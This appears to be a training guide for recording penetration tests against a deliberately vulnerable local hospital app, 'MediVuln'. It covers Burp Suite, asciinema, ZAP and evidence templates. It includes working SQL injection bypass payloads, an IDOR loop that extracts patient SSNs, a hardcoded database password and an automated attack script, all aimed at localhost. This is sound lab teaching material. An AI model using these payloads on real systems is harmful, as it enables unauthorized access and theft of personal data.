# Security Testing Tools Setup & Recording Guide

This guide shows you how to set up and use tools to test and **record** your penetration testing attempts on the MediVuln container.

---

## 🎯 Recommended Tool Stack

| Tool | Purpose | Records |
|------|---------|---------|
| **Burp Suite** | Web app testing (SQL injection, XSS, IDOR) | HTTP traffic, requests/responses |
| **asciinema** | Terminal session recording | Container commands, database access |
| **OWASP ZAP** | Automated vulnerability scanning | Detailed scan reports |
| **Docker logs** | Container activity monitoring | Application logs, errors |
| **Screenshots** | Visual evidence | Browser-based exploits |

---

## 1️⃣ Burp Suite Setup (Primary Tool)

### Installation

**Download:**
```bash
# macOS
brew install --cask burp-suite

# Or download from: https://portswigger.net/burp/communitydownload
```

### Configuration

1. **Start Burp Suite**
2. **Create a temporary project** (Community Edition)
3. **Configure Browser Proxy:**

**Chrome/Firefox:**
- Install FoxyProxy extension
- Add proxy:
  - Proxy IP: `127.0.0.1`
  - Port: `8080`

**Manual Browser Settings:**
```
HTTP Proxy: 127.0.0.1
Port: 8080
```

4. **Configure Burp:**
   - Go to **Proxy** → **Intercept** → Turn OFF initially
   - Go to **Proxy** → **HTTP History** (this records everything!)
   - Go to **Target** → **Scope** → Add: `http://localhost:5000`

### Recording with Burp Suite

**Everything is automatically recorded!**

**View Recorded Traffic:**
1. Go to **Proxy** → **HTTP History**
2. All requests/responses are saved here
3. Right-click any request → **Send to Repeater** (for replay)

**Export Records:**
```
1. Select requests in HTTP History
2. Right-click → Save items
3. Save as XML for later analysis
```

**Take Notes:**
```
1. Right-click request → Add comment
2. Highlight important requests
3. Tag by vulnerability type
```

### Example: Testing SQL Injection with Burp

```
1. Browse to http://localhost:5000/login with proxy enabled
2. Enter: username=admin' OR '1'='1'--
3. Check Burp → HTTP History
4. Find the POST /login request
5. Right-click → Send to Repeater
6. Modify and replay attacks
7. Screenshot the results
8. Add comment: "SQL Injection - Authentication Bypass"
```

---

## 2️⃣ asciinema (Terminal Recording)

**Best for:** Recording container commands, database access, Docker inspections

### Installation

```bash
# macOS
brew install asciinema

# Linux
sudo apt-get install asciinema

# Or via pip
pip3 install asciinema
```

### Usage

**Start Recording:**
```bash
# Start a new recording session
asciinema rec container_testing.cast

# Everything you type is now being recorded!
```

**Stop Recording:**
```bash
# Press Ctrl+D or type:
exit
```

**Play Recording:**
```bash
asciinema play container_testing.cast
```

**Upload to Share:**
```bash
asciinema upload container_testing.cast
# Returns a shareable URL
```

### Example Session

```bash
# Start recording
asciinema rec sql_injection_test.cast

# Test exposed database
echo "=== Testing Exposed MySQL Port ==="
mysql -h localhost -P 3306 -u hospital_admin -pHospital123!

# Inside MySQL
SHOW DATABASES;
USE hospital_db;
SELECT * FROM users;
exit

# Test container running as root
echo "=== Testing Container Root User ==="
docker exec medivuln_web whoami
docker exec medivuln_web id

# Check for secrets
echo "=== Checking for Exposed Secrets ==="
docker inspect medivuln_web | grep -i password

# Stop recording
exit
```

**Result:** Complete video replay of your terminal session!

---

## 3️⃣ OWASP ZAP (Automated Scanning)

**Best for:** Automated vulnerability discovery and professional reports

### Installation

```bash
# macOS
brew install --cask owasp-zap

# Or download: https://www.zaproxy.org/download/
```

### Quick Scan

1. **Start ZAP**
2. **Automated Scan:**
   - Click "Automated Scan"
   - URL: `http://localhost:5000`
   - Click "Attack"
3. **Wait** (5-10 minutes)
4. **View Results:**
   - Alerts tab shows all vulnerabilities
   - Each alert includes:
     - Description
     - Severity
     - Affected URLs
     - Solution

### Generate Report

```
1. After scan completes
2. Report → Generate HTML Report
3. Save as: zap_report_hospital_system.html
4. Open in browser for professional report
```

**Report includes:**
- Executive summary
- Risk breakdown
- Detailed findings
- Remediation advice

---

## 4️⃣ Terminal Script Command (Simple Alternative)

**Built-in to macOS/Linux - no installation needed!**

### Usage

```bash
# Start recording
script -a testing_session.log

# Do your testing
curl http://localhost:5000/api/patients
docker exec medivuln_web whoami

# Stop recording
exit

# View recording
cat testing_session.log
```

---

## 5️⃣ Docker Logs (Monitor Container Activity)

### Real-time Monitoring

```bash
# Follow logs in real-time
docker logs -f medivuln_web

# In another terminal, perform attacks
# Watch logs show your activity!
```

### Save Logs to File

```bash
# Save all logs
docker logs medivuln_web > container_logs.txt

# Save with timestamps
docker logs -t medivuln_web > container_logs_timestamped.txt
```

---

## 📸 Screenshot Tools

### Built-in Options

**macOS:**
- `Cmd + Shift + 4` - Select area
- `Cmd + Shift + 3` - Full screen

**Windows:**
- `Win + Shift + S` - Snipping tool
- Print Screen

**Linux:**
- `gnome-screenshot` or `scrot`

### Naming Convention

```
sqli_login_bypass_01.png
idor_patient_access_02.png
xss_search_payload_03.png
```

---

## 🎬 Complete Testing Session Workflow

### Session 1: Web Application Testing

```bash
# Terminal 1: Start container logs recording
docker logs -f medivuln_web > web_app_test_logs.txt

# Terminal 2: Start terminal recording
asciinema rec webapp_testing.cast

# 1. Start Burp Suite with proxy
# 2. Test SQL injection on login
# 3. Test IDOR by changing patient IDs
# 4. Test XSS in search
# 5. Screenshot each successful exploit
# 6. Stop Burp and save HTTP history

# Stop terminal recording
exit
```

### Session 2: Container Security Testing

```bash
# Start recording
asciinema rec container_security_test.cast

echo "=== Container Security Assessment ==="

# 1. Check running as root
docker exec medivuln_web whoami

# 2. Check privileged mode
docker inspect medivuln_web | grep -i privileged

# 3. Check exposed ports
nmap -sV localhost -p 3306,5000

# 4. Access database directly
mysql -h localhost -P 3306 -u hospital_admin -pHospital123! \
  -e "SELECT username, password FROM hospital_db.users;"

# 5. Check for secrets
docker inspect medivuln_web | grep -E "PASSWORD|SECRET"

# Stop recording
exit
```

### Session 3: API Testing

```bash
# Record API testing
asciinema rec api_testing.cast

echo "=== API Security Testing ==="

# 1. Test unauthenticated API access
curl http://localhost:5000/api/patients | jq '.' > stolen_data.json

# 2. Test SQL injection in search API
curl "http://localhost:5000/api/search?q=' OR '1'='1" | jq '.'

# 3. Test IDOR in API
for i in {1..10}; do
  echo "Patient $i:"
  curl -s "http://localhost:5000/api/patient/$i" | jq '.patient.ssn'
done

exit
```

---

## 📊 Organizing Your Evidence

### Folder Structure

```
evidence/
├── session_1_webapp/
│   ├── burp_history.xml
│   ├── screenshots/
│   │   ├── sqli_login.png
│   │   ├── idor_patient_2.png
│   │   └── xss_search.png
│   └── notes.md
├── session_2_container/
│   ├── container_security_test.cast
│   ├── docker_inspect.json
│   └── findings.md
├── session_3_api/
│   ├── api_testing.cast
│   ├── stolen_data.json
│   └── curl_commands.sh
└── reports/
    ├── zap_scan_report.html
    └── final_report.md
```

### Create Evidence Directory

```bash
mkdir -p evidence/{session_1_webapp/screenshots,session_2_container,session_3_api,reports}
```

---

## 🔥 Advanced: Automated Testing Script

Create a script to run all tests and record everything:

```bash
#!/bin/bash
# automated_pentest.sh

echo "🎯 Starting Automated Penetration Test"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
EVIDENCE_DIR="evidence/session_${TIMESTAMP}"
mkdir -p "$EVIDENCE_DIR"

# Start terminal recording
asciinema rec "${EVIDENCE_DIR}/full_test.cast" -c "
echo '=== SQL Injection Tests ==='
curl -X POST http://localhost:5000/login \
  -d \"username=admin' OR '1'='1'--&password=test\" -v

echo '=== IDOR Tests ==='
for i in {1..5}; do
  curl -s http://localhost:5000/api/patient/\$i | jq '.patient.full_name, .patient.ssn'
done

echo '=== Container Security Tests ==='
docker exec medivuln_web whoami
docker inspect medivuln_web | grep -i privileged

echo '=== Database Access Test ==='
mysql -h localhost -P 3306 -u hospital_admin -pHospital123! \
  -e 'SELECT COUNT(*) FROM hospital_db.patients;'

echo '✅ All tests complete!'
"

echo "📁 Evidence saved to: $EVIDENCE_DIR"
```

**Run it:**
```bash
chmod +x automated_pentest.sh
./automated_pentest.sh
```

---

## 📝 Documentation Template

After each testing session, document using this format:

```markdown
# Testing Session - [Date]

## Session Information
- **Tester:** [Your Name]
- **Date:** [Date/Time]
- **Target:** MediVuln Hospital System
- **Tools Used:** Burp Suite, asciinema, curl

## Vulnerabilities Tested

### 1. SQL Injection - Login
- **Recording:** session_1/burp_history.xml
- **Screenshot:** session_1/screenshots/sqli_login.png
- **Success:** ✅ Yes
- **Impact:** Authentication bypass
- **Notes:** Used payload: admin' OR '1'='1'--

### 2. IDOR - Patient Records
- **Recording:** session_1/idor_test.cast
- **Success:** ✅ Yes
- **Impact:** Accessed all 25 patient records
- **Evidence:** Extracted SSNs to stolen_data.json

## Tools Performance
- Burp Suite: Excellent for HTTP traffic recording
- asciinema: Perfect for terminal recordings
- OWASP ZAP: Generated comprehensive report

## Next Steps
- [ ] Test file upload vulnerability
- [ ] Test stored XSS
- [ ] Generate final report
```

---

## 🎓 Best Practices

1. **Always record BEFORE testing**
2. **Name files descriptively** (sqli_login_test.cast, not test1.cast)
3. **Take screenshots of successful exploits**
4. **Add comments/notes immediately** (don't wait!)
5. **Organize by vulnerability type**
6. **Keep original evidence** (don't edit)
7. **Create summary after each session**

---

## 🚀 Quick Start Commands

**Start a complete recorded session:**

```bash
# Terminal recording + container logs
asciinema rec testing_$(date +%Y%m%d).cast
docker logs -f medivuln_web > logs_$(date +%Y%m%d).txt &

# Your testing here...

# Stop when done
exit
```

**Generate OWASP ZAP report:**
```bash
# Open ZAP → Automated Scan → http://localhost:5000
# Wait for completion → Report → Generate HTML Report
```

---

## 📥 Sharing Your Findings

**asciinema recordings:**
```bash
asciinema upload your_test.cast
# Share the URL with instructors/team
```

**Create a findings package:**
```bash
tar -czf hospital_pentest_findings.tar.gz evidence/
# Email or upload this file
```

---

Now you're ready to record **professional-quality** penetration testing sessions! 🔐

**Recommended Starting Point:**
1. Start with Burp Suite for web app testing
2. Use asciinema for container/database testing
3. Take screenshots of visual exploits
4. Use the findings template to document

Good luck with your testing! 🎯
